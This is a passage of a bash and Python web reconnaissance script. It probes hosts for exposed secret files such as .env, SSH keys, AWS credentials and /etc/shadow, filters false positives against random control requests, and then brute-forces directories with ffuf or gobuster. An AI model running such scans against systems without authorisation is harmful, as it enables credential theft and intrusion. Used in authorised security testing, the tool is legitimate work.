                        grep -qaE -- '-----BEGIN (RSA |OPENSSH |EC |DSA |ENCRYPTED )?PRIVATE KEY-----' "$f" && { echo "PRIVATE KEY block"; return 0; } ;;
    */.htpasswd)        grep -qaE '^[^:[:space:]]+:\$[0-9a-z]+\$|^[^:[:space:]]+:\{[A-Z]+\}' "$f" && { echo "htpasswd hash"; return 0; } ;;
    */.htaccess)        grep -qaE '^(RewriteEngine|RewriteRule|DirectoryIndex|Require |Order |Deny |Allow |<IfModule)' "$f" && { echo "htaccess directives"; return 0; } ;;
    */web.config)       grep -qa '<configuration' "$f" && grep -qaE '<system\.(web|webServer)' "$f" && { echo "IIS web.config"; return 0; } ;;
    */Dockerfile)       grep -qaE '^(FROM|RUN|COPY|CMD)[[:space:]]' "$f" && { echo "Dockerfile"; return 0; } ;;
    */docker-compose.yml|*/docker-compose.yaml)
                        grep -qaE '^(services|version):' "$f" && { echo "docker-compose"; return 0; } ;;
    */.gitlab-ci.yml)   grep -qaE '^(stages|before_script|script|image):' "$f" && { echo "gitlab-ci"; return 0; } ;;
    */.travis.yml)      grep -qaE '^(language|script|before_install):' "$f" && { echo "travis-ci"; return 0; } ;;
    */Jenkinsfile)      grep -qaE '(pipeline[[:space:]]*\{|agent[[:space:]]*\{|stage[[:space:]]*\{)' "$f" && { echo "Jenkinsfile"; return 0; } ;;
    */config.yml|*/config.yaml|*/config.json|*/settings.json)
                        grep -qaE '(database|password|secret|key|host|dsn|api[_-]?key)' "$f" && { echo "config with credentials keys"; return 0; } ;;
    */wp-config.php|*/config.php|*/db.php|*/settings.php|*/wp-config*.php)
                        grep -qaE '(\$wpdb|DB_PASSWORD|DB_NAME|table_prefix|\$_(DB|ENV)|define[[:space:]]*\()' "$f" \
                          && { echo "PHP SOURCE (define/\$wpdb) — source disclosure"; return 0; } ;;
    */phpinfo.php|*/info.php|*/test.php|*/i.php)
                        grep -qaE 'PHP Version|phpinfo\(\)' "$f" && { echo "phpinfo output"; return 0; } ;;
    */swagger.json|*/swagger/v1/swagger.json|*/api-docs|*/v1/api-docs|*/openapi.json)
                        grep -qaE '"(swagger|openapi)"[[:space:]]*:' "$f" && { echo "swagger/openapi spec"; return 0; } ;;
    */server-status)    grep -qa 'Apache Server Status for' "$f" && { echo "Apache server-status"; return 0; } ;;
    */server-info)      grep -qa 'Apache Server Information' "$f" && { echo "Apache server-info"; return 0; } ;;
    */actuator*)        grep -qaE '"_links"|"status"[[:space:]]*:' "$f" && { echo "Spring actuator"; return 0; } ;;
    */.DS_Store)        grep -qa 'Bud1' "$f" && { echo "DS_Store (Bud1 magic)"; return 0; } ;;
    */etc/passwd)       grep -qaE '^root:[^:]*:0:0:' "$f" && { echo "/etc/passwd (root: entry)"; return 0; } ;;
    */etc/shadow)       grep -qaE '^root:[^:]+' "$f" && { echo "/etc/shadow"; return 0; } ;;
    */proc/self/environ)grep -qa 'PATH=' "$f" && ! secrets_body_is_html "$f" && { echo "process environ"; return 0; } ;;
    *.sql|*/dump.sql|*/db.sql|*/database.sql|*/backup.sql)
                        grep -qaE 'INSERT INTO|CREATE TABLE|mysqldump|DATABASE[[:space:]]+NAME' "$f" && { echo "SQL dump"; return 0; } ;;
    *.zip)              [[ "$(head -c2 "$f" | od -An -tx1 | tr -d ' \n')" == "504b" ]] && { echo "ZIP archive (PK magic)"; return 0; } ;;
    *.tar.gz|*.tgz)     [[ "$(head -c2 "$f" | od -An -tx1 | tr -d ' \n')" == "1f8b" ]] && { echo "gzip archive"; return 0; } ;;
    */error_log|*/access.log|*/debug.log|*/app.log|*/logs/debug.log|*/error.log)
                        grep -qaE '(\[[0-9]{2}:[0-9]{2}:[0-9]{2}|[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+[[:space:]]+-[[:space:]]+-|TRACE|DEBUG:)' "$f" \
                          && { echo "log file"; return 0; } ;;
    */backup.tar|*/site.tar|*/www.zip)  ;;
    *.bak|*.old|*.backup) ;;
  esac
  return 1
}

# secrets_expect_html <path> — 0 (true) when a 200 body for this path is
# SUPPOSED to be HTML (a route), so the catch-all test must not fire on it.
# Everything else expects a file/text body, and an HTML answer means a router
# served its index page instead of the file.
secrets_expect_html() {
  case "$1" in
    */admin|*/admin/|*/administrator|*/administrator/|*/wp-admin|*/wp-admin/|\
    */wp-login.php|*/phpmyadmin|*/phpmyadmin/|*/adminer.php|*/console|*/debug|\
    */swagger-ui.html|*/graphql|*/graphiql|*/playground|*/server-status|\
    */server-info|*/actuator|*/actuator/*|*/backup|*/api/v1|*/api/v2|*/login|\
    */phpinfo.php|*/info.php|*/test.php|*/elmah.axd|*/trace.axd|*/error_log)
      return 0 ;;
  esac
  return 1
}

# secrets_is_public <path> — these files are deliberately world-readable; a hit
# is worth recording but must never inflate "sensitive files".
secrets_is_public() {
  case "$1" in
    */robots.txt|*/sitemap.xml|*/.well-known/security.txt|*/crossdomain.xml|\
    */clientaccesspolicy.xml|*/package.json|*/package-lock.json|*/yarn.lock|\
    */composer.json|*/composer.lock) return 0 ;;
  esac
  return 1
}

# secrets_is_auth_path <url> — a redirect that LANDS on an auth endpoint is the
# "exists but gated behind a login" case, and is reported as AUTH rather than
# discarded: the path was recognised, it simply needs a session.
secrets_is_auth_path() {
  [[ "$1" =~ /(login|log-in|signin|sign-in|auth|oauth|sso|account|register|wp-login|session|dashboard)([/?#]|$) ]] \
    || [[ "$1" == *"?next="* ]] || [[ "$1" == *"?redirect="* ]] || [[ "$1" == *"return_to="* ]]
}

phase_secrets() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 5: SECRET FILE SCAN ══════════${NC}"
  local LIVE="$OUTDIR/live/urls.txt"
  local OUT="$OUTDIR/vulns/sensitive_files.txt"
  local REJ="$OUTDIR/vulns/sensitive_files.rejected.txt"
  local PUB="$OUTDIR/vulns/public_files.txt"
  # `|| return 0`, not bare `return`: a bare return inherits the exit status of
  # the FAILED `[[ -s ]]` test (1), so "no live URLs yet" would be reported as
  # a phase failure rather than the successful skip it is.
  if [[ ! -s "$LIVE" ]]; then
    phase_skip "secrets" "no live URLs"
    return 0
  fi

  local SENSITIVE=(
    "/.git/config" "/.git/HEAD" "/.svn/entries" "/.env" "/.env.local" "/.env.production"
    "/.env.backup" "/.env.old" "/config.php" "/config.json" "/config.yml" "/wp-config.php"
    "/.htaccess" "/.htpasswd" "/web.config" "/phpinfo.php" "/info.php" "/test.php"
    "/backup.zip" "/backup.tar.gz" "/backup.sql" "/dump.sql" "/db.sql" "/database.sql"
    "/.DS_Store" "/Thumbs.db" "/.well-known/security.txt" "/robots.txt" "/sitemap.xml"
    "/crossdomain.xml" "/clientaccesspolicy.xml" "/swagger.json" "/swagger-ui.html"
    "/graphql" "/graphiql" "/playground" "/.aws/credentials" "/.ssh/id_rsa"
    "/id_rsa" "/.bash_history" "/composer.json" "/composer.lock"
    "/package.json" "/package-lock.json" "/yarn.lock" "/.dockerignore" "/Dockerfile"
    "/docker-compose.yml" "/.gitlab-ci.yml" "/.travis.yml" "/Jenkinsfile"
    "/server-status" "/server-info" "/.well-known/openid-configuration"
    "/actuator" "/actuator/env" "/actuator/health" "/actuator/info"
    "/console" "/admin" "/administrator" "/wp-admin" "/wp-login.php"
    "/phpmyadmin" "/adminer.php" "/elmah.axd" "/trace.axd" "/debug"
    "/api-docs" "/api/v1" "/api/v2" "/v1/api-docs" "/swagger/v1/swagger.json"
    "/.vscode/settings.json" "/.idea/workspace.xml" "/error_log"
    "/access.log" "/error.log" "/debug.log" "/app.log" "/logs/debug.log"
    "/proc/self/environ" "/etc/passwd" "/etc/shadow"
  )

  # Work area lives under OUTDIR, never /tmp: a system tmp reaper once deleted
  # the scratch dir mid-run and every `-o` write failed silently, which made
  # size_download read 0 and poisoned the analysis that followed.
  local WORK="$OUTDIR/scan/.secrets_work"
  rm -rf "$WORK"; mkdir -p "$WORK"
  local BASE_TSV="$WORK/base.tsv" PROBE_TSV="$WORK/probes.tsv"
  : > "$BASE_TSV"; : > "$PROBE_TSV"; : > "$OUT"; : > "$REJ"; : > "$PUB"

  # Control paths must be unguessable — a predictable control that happens to
  # exist (or that a router treats specially) defeats the whole test.
  local C1="/.recon-ctl-$(openssl rand -hex 6 2>/dev/null || echo $$x1)"
  local C2="/.recon-ctl-$(openssl rand -hex 6 2>/dev/null || echo $$x2)"
  local UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

  local i=0 total=${#SENSITIVE[@]}
  while read -r base; do
    [[ "$base" =~ ^https?:// ]] || base="https://$base"
    local host="${base#*://}"; host="${host%%/*}"
    [[ -z "$host" ]] && continue

    # --- baseline: two control probes, serial (they gate everything) --------
    local bidx=0
    for ctl in "$C1" "$C2"; do
      local bbody="$WORK/base.$bidx.$BASHPID"
      local r br
      r=$(curl -skL --max-redirs 5 --max-time 10 -A "$UA" -o "$bbody" \
            -w $'%{http_code}\t%{size_download}\t%{url_effective}' \
            "${base}${ctl}" 2>/dev/null)
      IFS=$'\t' read -r br bsz beff <<< "$r"
      local bmd5=""
      [[ -s "$bbody" ]] && bmd5=$(md5sum "$bbody" 2>/dev/null | cut -d' ' -f1)
      printf '%s\t%s\t%s\t%s\t%s\t%s\n' "$host" "${br:-0}" "${bsz:-0}" "$bmd5" "$bbody" "${beff:-}" >> "$BASE_TSV"
      bidx=$((bidx + 1))
    done

    # --- the scan itself, fanned out over paths ----------------------------
    for path in "${SENSITIVE[@]}"; do
      (
        local body="$WORK/p.${BASHPID}.$RANDOM" r c sz nr eff m
        r=$(curl -skL --max-redirs 5 --max-time 10 -A "$UA" -o "$body" \
              -w $'%{http_code}\t%{size_download}\t%{num_redirects}\t%{url_effective}' \
              "${base}${path}" 2>/dev/null)
        IFS=$'\t' read -r c sz nr eff <<< "$r"
        m=""
        if [[ -s "$body" ]]; then m=$(md5sum "$body" 2>/dev/null | cut -d' ' -f1); else rm -f "$body"; body=""; fi
        # 404 bodies are never consulted — drop them immediately.
        if [[ "$c" == "404" ]]; then rm -f "$body"; body=""; fi
        printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' \
          "$host" "$path" "${c:-0}" "${sz:-0}" "${nr:-0}" "${eff:-}" "$m" "$body" >> "$PROBE_TSV"
      ) &
      ((i++))
      if (( i % 40 == 0 )); then wait; fi
    done
  done < "$LIVE"
  wait

  # --- one pass of classification ------------------------------------------
  # argv, not stdin: piping into `python3 - <<PY` makes the heredoc and the
  # pipe fight over fd 0 and silently swallow the data (a bug that already
  # cost a keep/drop counter once).
  python3 - "$BASE_TSV" "$PROBE_TSV" "$OUT" "$REJ" "$PUB" "${C1}" "${C2}" <<'PY'
import hashlib, os, re, sys

base_tsv, probe_tsv, out_f, rej_f, pub_f, c1, c2 = sys.argv[1:8]
AUTH_RE = re.compile(r'/(login|log-in|signin|sign-in|auth|oauth|sso|account|'
                     r'register|wp-login|session|dashboard)([/?#]|$)', re.I)
HTML_RE = re.compile(rb'<!doctype\s+html|<html[\s>]', re.I)

def read(p):
    try:
        with open(p, 'rb') as fh: return fh.read()
    except Exception:
        return b''

# --- baselines: host -> list of dict(code, size, md5, body) ----------------
base = {}
for line in open(base_tsv, encoding='utf-8', errors='replace'):
    f = line.rstrip('\n').split('\t')
    if len(f) < 6: continue
    host, code, size, md5, body, eff = f[0], f[1], f[2], f[3], f[4], f[5]
    base.setdefault(host, []).append(
        {'code': code, 'size': int(size or 0), 'md5': md5, 'body': read(body)})

def is_html(b):   return bool(b) and bool(HTML_RE.search(b[:8192]))
def same(a, b):   return a == b
def near(a, b):   # dynamic pages jitter a few hundred bytes; equal pages do not
    if not a or not b: return False
    if abs(len(a) - len(b)) > max(int(0.05 * min(len(a), len(b))), 2048): return False
    return is_html(a) and is_html(b)

hits, rejects, publics = [], [], []
ctr = 0

for line in open(probe_tsv, encoding='utf-8', errors='replace'):
    f = line.rstrip('\n').split('\t')
    if len(f) < 8: continue
    host, path, code, size, nred, eff, md5, bodypath = f[:8]
    size = int(size or 0)
    body = read(bodypath)
    bl = base.get(host, [])
    bmd5 = {b['md5'] for b in bl if b['md5']}
    bcode = {b['code'] for b in bl}
    bbody = [b['body'] for b in bl if b['body']]
    ctr += 1
    tail = f"\t{host}{path}"

    def rej(reason):
        rejects.append(f"{reason}\tHTTP {code}\t{size}\t{host}{path}")

    # 1. nothing there
    if code == '404':
        rej('NOTFOUND'); continue

    # 2. landed on an auth endpoint → exists, gated (kept, clearly labelled)
    # Compare the URL *path component*, never the whole string: a gate like
    # /login?next=/.env ENDS with the requested path, so `endswith(path)`
    # wrongly concluded "landed on itself" and dropped every genuine AUTH.
    # Also require that the control did NOT land on the same page — a host
    # that 302s everything (including nonsense) to /login is a baseline, not
    # evidence that this particular path exists.
    from urllib.parse import urlparse
    effpath = (urlparse(eff or '').path or '').rstrip('/')
    if AUTH_RE.search(eff or '') and effpath != (path or '').rstrip('/'):
        if md5 and md5 in bmd5:
            rej('AUTH-BASELINE (control lands on the same auth page)')
        else:
            hits.append(f"AUTH\tHTTP {code}\t{size}\t{host}{path} -> {eff}")
        continue

    if code in ('200', '201', '203', '204'):
        # 3. catch-all router: HTML answer for a path that is never HTML
        if not body:
            rej('EMPTY-200 (executed, no content leaked)'); continue
        expect_html = re.search(
            r'/(admin/?|administrator/?|wp-admin/?|wp-login\.php|phpmyadmin/?|'
            r'adminer\.php|console|debug|swagger-ui\.html|graphql|graphiql|'
            r'playground|server-status|server-info|actuator|backup|api/v[12]|'
            r'login|phpinfo\.php|info\.php|test\.php|elmah\.axd|trace\.axd|'
            r'error_log)([/?]|$)', path, re.I)
        if not expect_html and is_html(body):
            rej('SOFT404-HTML (router served its page, not the file)'); continue

        # 4. content signature → the real thing
        #    (implemented in bash: secrets_signature)
        # 5. byte-identical to the control response
        if md5 and md5 in bmd5:
            rej('SOFT404-BODY (identical to control response)'); continue
        # 6. same page with timestamp jitter
        if any(near(body, bb) for bb in bbody):
            rej('SOFT404-SIMILAR (same size/page as control)'); continue

        # 7. public-by-design
        if re.search(r'/(robots\.txt|sitemap\.xml|\.well-known/security\.txt|'
                     r'crossdomain\.xml|clientaccesspolicy\.xml|package\.json|'
                     r'package-lock\.json|yarn\.lock|composer\.json|composer\.lock)$',
                     path, re.I):
            publics.append(f"PUBLIC\tHTTP {code}\t{size}\t{host}{path}")
            continue

        # Needs the bash signature table — body BYTES must never enter the
        # JSON (json.dump cannot serialise them); the path to the file is enough.
        hits.append((code, size, host, path, bodypath))
        continue

    # 8. refusal that only THIS path gets → discriminating signal
    if code in ('401', '403', '405', '407', '451'):
        if code in bcode:
            rej('BASELINE-REFUSAL (host refuses control paths too)'); continue
        hits.append(f"DENIED\tHTTP {code}\t{size}\t{host}{path} (control gave {sorted(bcode)})")
        continue

    # 9. anything else after -L: a redirect loop / limit / odd code
    if code.startswith('3'):
        rej('REDIRECT-UNRESOLVED (%s hops, lands %s)' % (nred, eff or '?')); continue
    rej('NON-INDICATIVE')

# The signature test needs bash's table, so pass the survivors back out.
# Hits collected as tuples above still need it — resolve here via subprocess-free
# re-dispatch: write them for the bash stage to finish.
import json
json.dump({'pending': [h for h in hits if isinstance(h, tuple)],
           'final': [h for h in hits if isinstance(h, str)],
           'rejects': rejects, 'publics': publics},
          open(out_f + '.json', 'w'))

with open(rej_f, 'w') as fh: fh.write('\n'.join(rejects) + ('\n' if rejects else ''))
with open(pub_f, 'w') as fh: fh.write('\n'.join(publics) + ('\n' if publics else ''))
open(out_f, 'w').close()
print(f"  probe records: {ctr}; "
      f"pre-signature hits: {len(hits)}; rejects: {len(rejects)}; public: {len(publics)}")
PY
  local py_rc=$?

  if [[ $py_rc -ne 0 || ! -f "$OUT.json" ]]; then
    err "classification failed (python rc=$py_rc) — falling back to raw status output"
    # Fail safe: never leave an empty result set behind on a tooling error.
    cp "$PROBE_TSV" "$OUT" 2>/dev/null || : > "$OUT"
    phase_skip "secrets" "classifier error"
    return 0
  fi

  # Finish the survivors in bash: signature table lives here because it is
  # plain grep work over a few hundred files, not thousands.
  python3 - "$OUT.json" <<'PY' > "$WORK/pending.tsv"
import json, sys
d = json.load(open(sys.argv[1]))
for h in d['pending']:
    code, size, host, path, bodypath = h
    print(f"{code}\t{size}\t{host}\t{path}\t{bodypath or ''}")
PY
  local pcount=0
  while IFS=$'\t' read -r c sz h p bp; do
    [[ -z "$p" ]] && continue
    local label=""
    if label=$(secrets_signature "$p" "$bp"); then
      printf 'CONFIRMED\tHTTP %s\t%s\t%s%s\t(%s)\n' "$c" "$sz" "$h" "$p" "$label" >> "$OUT"
    else
      printf 'REVIEW\tHTTP %s\t%s\t%s%s\t(unverified body — open manually)\n' "$c" "$sz" "$h" "$p" >> "$OUT"
    fi
    pcount=$((pcount + 1))
  done < "$WORK/pending.tsv"

  # Merge the python-final verdicts (AUTH/DENIED) in.
  # `import json` here is load-bearing: without it this block dies with
  # NameError on line 2, every AUTH/DENIED verdict vanishes from the report,
  # and the phase still exits 0 printing a "successful" summary.
  python3 - "$OUT.json" "$OUT" <<'PY'
import json, sys
d = json.load(open(sys.argv[1]))
with open(sys.argv[2], 'a') as fh:
    for line in d['final']:
        fh.write(line + '\n')
PY

  local sc=$(count_lines "$OUT")
  local rc=$(count_lines "$REJ") pc=$(count_lines "$PUB")
  if [[ "$sc" -gt 0 ]]; then
    warn "Sensitive file candidates (verified vs control): $sc"
    head -25 "$OUT"
  else
    info "No sensitive files survived control validation"
  fi
  [[ "$rc" -gt 0 ]] && info "  rejected by baseline/content checks: $rc (see sensitive_files.rejected.txt)"
  [[ "$pc" -gt 0 ]] && info "  public-by-design files: $pc (see public_files.txt)"

  rm -rf "$WORK"
  # Record that this phase genuinely executed (see phase_stat).
  phase_done "secrets"
}

# ============================================================================
#  PHASE 6 — DIRECTORY / PATH BRUTE FORCE  (baseline + redirect aware)
# ============================================================================
# The first run produced 31,401 "directories" from 9 hosts, and a control
# probe showed why: 6 of those 9 hosts NEVER return 404.
#
#   admin  4750x302   books   4750x403   chat    4750x401
#   bharti 4620x301   cds     4620x301   admissions 2658x500
#
# With `-mc 200,204,301,302,307,401,403,405,500` every one of those responses
# is a "hit", so the phase measured each host's default answer rather than
# anything path-specific. Only 9 of 31,401 rows were 200.
#
# Two controls now go into the wordlist BEFORE the real entries. Their
# responses are the host's signature for "this path does not exist", captured
# in ffuf's own units (status_code, content_length, content_words,
# content_lines), and any row carrying that exact signature is dropped. A
# response you would have got for a random string is not a finding.
#
# A second filter kills the SEO/fuzzy redirect class the baseline cannot see:
# on blog, `/23` answered 301 → `/23rd-kargil-vijay-diwas-…/`. The path did not
# exist; the router guessed a slug. Redirect target == request path (modulo a
# trailing slash) is a real directory; anything else is a guess.
#
# Also fixes: `cat *.txt | sort -u` used to interleave ffuf's CSV header row
# into the middle of the data (it showed up as a literal `status_code` line in
# the status histogram), and the scheme was hard-coded to https even though
# live/urls.txt already carries it.
# ============================================================================
#  PHASE 6 — live brute-force progress bar
# ============================================================================
# ffuf and gobuster both report exact progress, but Phase 6 used to silence
# both: ffuf ran with `-s` (which suppresses progress AND match output) and
# gobuster with `-q`, each with `2>/dev/null`. A sweep can run for minutes
# per host, so the phase looked frozen — indistinguishable from a hang.
#
# The numbers come from the tools, not from estimates:
#   ffuf     stderr: Progress: [1491/1500] :: Job [1/1] :: 120 req/sec :: ...
#   gobuster stderr: \r\e[2KProgress: 1055 / 3000 (35.17%)
# With stderr redirected to a file neither tool writes a newline between
# frames, so the stream is one growing line. The newest COMPLETE frame is
# taken with a pattern that demands ffuf's closing `]` or gobuster's
# `(NN%)`, so a frame cut off mid-write falls back to the previous one
# instead of yielding a bogus total such as "1491/15".
#
# gobuster is the awkward one: it only emits progress when its stdout is
# /dev/null — a file or a pipe on stdout silences it entirely (verified 3/3
# alternating trials). So bf_run always sends the tool's stdout to /dev/null
# and keeps results in the tool's own -o file, which is where the filtering
# pass reads them from anyway. The same redirect keeps the log exactly as
# quiet as it was when ffuf ran under `-s`.
#
# Where the bar is drawn matters as much as the bar: this script runs
# `exec > >(tee -a "$LOGFILE") 2>&1`, so anything written to stdout/stderr
# is duplicated into the session log, and a \r-redrawn bar written there
# would leave hundreds of stale frames behind. With a controlling terminal
# the bar goes straight to /dev/tty — live on screen, absent from the log.
# Without one (cron, CI, nohup) it degrades to one plain line every few
# seconds on stderr, which reads cleanly in a log file.

BF_RE='Progress: *\[[0-9]+/[0-9]+\]|Progress: *[0-9]+ */ *[0-9]+ *\([0-9.]+%\)'
BF_TTY=""
{ : > /dev/tty; } 2>/dev/null && BF_TTY="/dev/tty"
BF_DONE=0
BF_TOTAL=0
BF_RATE=""
BF_LASTLINE=0

# bf_parse <file> — refresh BF_DONE / BF_TOTAL / BF_RATE from the newest
# complete progress frame in <file>. A no-op until the tool reports.
bf_parse() {
  local chunk fr
  [[ -s "$1" ]] || return 0
  chunk=$(tail -c 4096 "$1" 2>/dev/null) || return 0
  fr=$(printf '%s' "$chunk" | grep -oE "$BF_RE" | tail -n 1)
  if [[ -n "$fr" ]] && [[ "$fr" =~ \[?([0-9]+)[[:space:]]*/[[:space:]]*([0-9]+) ]]; then
    BF_DONE="${BASH_REMATCH[1]}"
    BF_TOTAL="${BASH_REMATCH[2]}"
  fi
  fr=$(printf '%s' "$chunk" | grep -oE '[0-9]+ req/sec' | tail -n 1)
  # ffuf reports "0 req/sec" on its final frame as it winds down. Showing
  # either that or a stale pre-wind-down rate beside "100% ... done" reads as
  # a stall, so a zero rate clears the display rather than freezing it.
  if [[ -n "$fr" ]]; then
    if [[ "$fr" == "0 req/sec" ]]; then BF_RATE=""; else BF_RATE="$fr"; fi
  fi
  return 0
}

# bf_tty_out <text> [force] — write one frame of the bar. To /dev/tty when a
# terminal exists (so the tee'd log never sees the redraws), otherwise to
# stderr at most once per BF_INTERVAL seconds so a long sweep cannot bury
# the log in progress lines. force=1 writes regardless of the throttle.
bf_tty_out() {
  local force="${2:-0}" now
  if [[ -n "$BF_TTY" ]]; then
    { printf '\r\033[2K%s' "$1" > "$BF_TTY"; } 2>/dev/null
    return 0
  fi
  now=$(date +%s)
  if (( force )) || (( now - BF_LASTLINE >= ${BF_INTERVAL:-5} )); then
    printf '%s\n' "$1" >&2
    BF_LASTLINE=$now
  fi
  return 0
}

# bf_bar <label> [extra] [force] — draw one frame from BF_DONE/BF_TOTAL/BF_RATE.
# The label is kept short (tool + host index): the `log` line directly above
# the bar already names the host, and a long frame would wrap, which a \r
# redraw cannot undo.
bf_bar() {
  local label="$1" extra="${2:-}" force="${3:-0}"
  local pct=0 width=24 filled bar line
  if [[ "$BF_TOTAL" =~ ^[0-9]+$ ]] && (( BF_TOTAL > 0 )); then
    pct=$(( BF_DONE * 100 / BF_TOTAL ))
    if (( pct > 100 )); then pct=100; fi
    filled=$(( pct * width / 100 ))
    bar=$(printf '%*s' "$filled" '' | tr ' ' '#')
    bar+=$(printf '%*s' $(( width - filled )) '' | tr ' ' '-')
    line=$(printf '%s [%s] %3d%% %s/%s%s%s' "$label" "$bar" "$pct" \
           "$BF_DONE" "$BF_TOTAL" "${BF_RATE:+ $BF_RATE}" "${extra:+ $extra}")
  else
    line=$(printf '%s %s' "$label" "${extra:-running}")
  fi
  bf_tty_out "$line" "$force"
  return 0
}

# bf_run <outdir> <label> <total-hint> <command...>
# Run <command...> with stdin detached, stdout discarded (results live in the
# tool's own -o file) and stderr captured to a scratch file, drawing a live
# progress bar from that stream until the command exits. Returns the
# command's exit status.
bf_run() {
  local outdir="$1" label="$2" hint="${3:-0}"; shift 3
  local pf="$outdir/.bfprog.$$" pid rc extra
  BF_DONE=0; BF_TOTAL="$hint"; BF_RATE=""; BF_LASTLINE=0
  : > "$pf"
  "$@" < /dev/null > /dev/null 2> "$pf" &
  pid=$!
  while kill -0 "$pid" 2>/dev/null; do
    bf_parse "$pf"
    bf_bar "$label"
    sleep 0.4
  done
  wait "$pid"; rc=$?
  bf_parse "$pf"
  if (( rc == 0 )); then
    # the tool finished: report completion even if its last frame was a tick
    # short of 100%, and equally when it emitted no frames at all
    if [[ "$BF_TOTAL" =~ ^[0-9]+$ ]] && (( BF_TOTAL > 0 )); then
      BF_DONE="$BF_TOTAL"
    fi
    extra="done"
  else
    extra="exit $rc"
  fi
  bf_bar "$label" "$extra" 1
  if [[ -n "$BF_TTY" ]]; then { printf '\n' > "$BF_TTY"; } 2>/dev/null; fi
  rm -f "$pf"
  return "$rc"
}

phase_dirs() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 6: DIRECTORY BRUTE FORCE ══════════${NC}"
  local LIVE="$OUTDIR/live/urls.txt"
  local DOUT="$OUTDIR/dirs"
  if [[ ! -s "$LIVE" ]]; then
    phase_skip "dirs" "no live URLs"
    return 0
  fi
  if [[ -z "$WL" ]]; then
    warn "No wordlist found — skipping dir brute"
    phase_skip "dirs" "no wordlist"
    return 0
  fi
  mkdir -p "$DOUT"
  # .bfprog.* is bf_run's per-host scratch stream; cleared here so a run that
  # was killed mid-sweep cannot leave one behind for the next to inherit.
  rm -f "$DOUT"/*.ffuf.csv "$DOUT"/*.raw "$DOUT"/.bfprog.*

  # Only brute first N hosts to avoid explosion
  local targets
  targets=$(head -10 "$LIVE")

  # Host counter for the bar: "ffuf 3/10" locates the sweep without counting
  # log lines by hand. The bar itself stays short because the `log` line
  # directly above it already names the host.
  local n_targets idx=0
  n_targets=$(printf '%s\n' "$targets" | grep -c '^')

  # Two independent random controls: if they disagree with each other the host
  # is dynamic and an exact-tuple filter would be unreliable, so the python
  # stage is told and degrades to status-only matching.
  local CTL1="zzreconctl$(openssl rand -hex 5 2>/dev/null || echo $$a)"
  local CTL2="zzreconctl$(openssl rand -hex 5 2>/dev/null || echo $$b)"
  # Requests/second: unlimited by default produced a Cloudflare 429 mid-run on
  # books.majorkalshiclasses.com, and a 429 is both rude and useless data.
  local RATE="${RECON_RATE:-150}"

  # Controls are probed with curl rather than smuggled into the wordlist:
  # a healthy host answers 404, and 404 is not in -mc, so a control word would
  # never appear in ffuf's output — leaving the filter with nothing to
  # calibrate against exactly where it matters most. Two explicit probes give
  # the baseline even when the answer is "no such path".
  # Format passed downstream: "<status>:<size>,<status>:<size>"
  local CTLPAIR="" ctl_r ctl_c ctl_s _c _ctlpath

  while read -r url; do
    [[ "$url" =~ ^https?:// ]] || url="https://$url"
    url="${url%/}"
    local host="${url#*://}"; host="${host%%/*}"
    [[ -z "$host" ]] && continue
    local fname="$DOUT/${host//[:\/]/_}.ffuf.csv"

    # Per-host control probe (see note above). The paths are the SAME random
    # words that go into the ffuf wordlist, so the curl baseline and any
    # ffuf-captured control row describe literally the same request and the
    # two can be cross-checked. Reset each iteration so a failed probe on one
    # host cannot leak that host's baseline into the next.
    CTLPAIR=""
    for _c in "$CTL1" "$CTL2"; do
      ctl_r=$(curl -sk -o /dev/null --max-time 8 \
                -w $'%{http_code}\t%{size_download}' "$url/$_c" 2>/dev/null)
      IFS=$'\t' read -r ctl_c ctl_s <<< "$ctl_r"
      CTLPAIR="${CTLPAIR:+$CTLPAIR,}${ctl_c:-000}:${ctl_s:-0}"
    done
    # Persist per host: the filter runs once after the loop, so the baseline
    # has to be handed over through a file, not a shell variable. The key must
    # use the SAME sanitised form as the CSV filename (${host//[:\/]/_}) or the
    # lookup silently misses and every host reads as "dynamic, no baseline".
    printf '%s' "$CTLPAIR" > "$DOUT/.ctl.${host//[:\/]/_}"

    # Controls first in the wordlist: if their status lands in -mc they show
    # up in ffuf's own output, giving a baseline in ffuf's own units
    # (content_length/words/lines) — a cross-check on the curl numbers.
    local wltmp="$DOUT/.wl.$$"
    { printf '%s\n%s\n' "$CTL1" "$CTL2"; cat "$WL"; } > "$wltmp"
    idx=$(( idx + 1 ))

    # Wordlist size is the bar's denominator, known before the tool's first
    # frame so the bar reads 0/N rather than blank while it warms up.
    local wlcount
    wlcount=$(( 0 + $(wc -l < "$wltmp") ))

    if [[ -n "${TOOLS[ffuf]}" ]]; then
      log "ffuf → $host"
      # -s dropped: it silenced ffuf's progress feed along with its match
      # output. Matches still reach -o, and bf_run sends stdout to /dev/null,
      # so the log stays exactly as quiet as it was under -s.
      bf_run "$DOUT" "ffuf $idx/$n_targets" "$wlcount" \
        "${TOOLS[ffuf]}" -u "$url/FUZZ" -w "$wltmp" -mc 200,204,301,302,307,401,403,405,500 \
        -t "$THREADS" -timeout 8 -rate "$RATE" -H "User-Agent: Mozilla/5.0" \
        -o "$fname" -of csv
    elif [[ -n "${TOOLS[gobuster]}" ]]; then
      log "gobuster → $host"
      # -q dropped: it silenced gobuster's progress feed, and bf_run's
      # stdout=/dev/null is the only condition under which gobuster emits
      # progress at all. Found paths still land in the -o file.
      bf_run "$DOUT" "gobuster $idx/$n_targets" "$wlcount" \
        "${TOOLS[gobuster]}" dir -u "$url" -w "$wltmp" -t "$THREADS" \
        --no-error -x php,html,js,txt,bak,old,zip -o "$DOUT/${host//[:\/]/_}.raw"
    elif [[ -n "${TOOLS[dirsearch]}" ]]; then
      log "dirsearch → $host"
      # Left as-is apart from routing: --format=csv is not a dirsearch option
      # (v0.4.4 spells it -O csv) and the tool currently fails to import
      # psycopg — both are reported separately rather than changed blind.
      bf_run "$DOUT" "dirsearch $idx/$n_targets" "$wlcount" \
        "${TOOLS[dirsearch]}" -u "$url" -w "$wltmp" -t "$THREADS" -q \
        --format=csv -o "$DOUT/${host//[:\/]/_}.raw"
    fi
    rm -f "$wltmp"
  done <<< "$targets"

  # API brute force with API wordlist
  if [[ -n "$WL_API" ]]; then
    log "API endpoint brute force..."
    local first url0 host0
    url0=$(head -1 "$LIVE"); [[ "$url0" =~ ^https?:// ]] || url0="https://$url0"
    url0="${url0%/}"
    host0="${url0#*://}"; host0="${host0%%/*}"
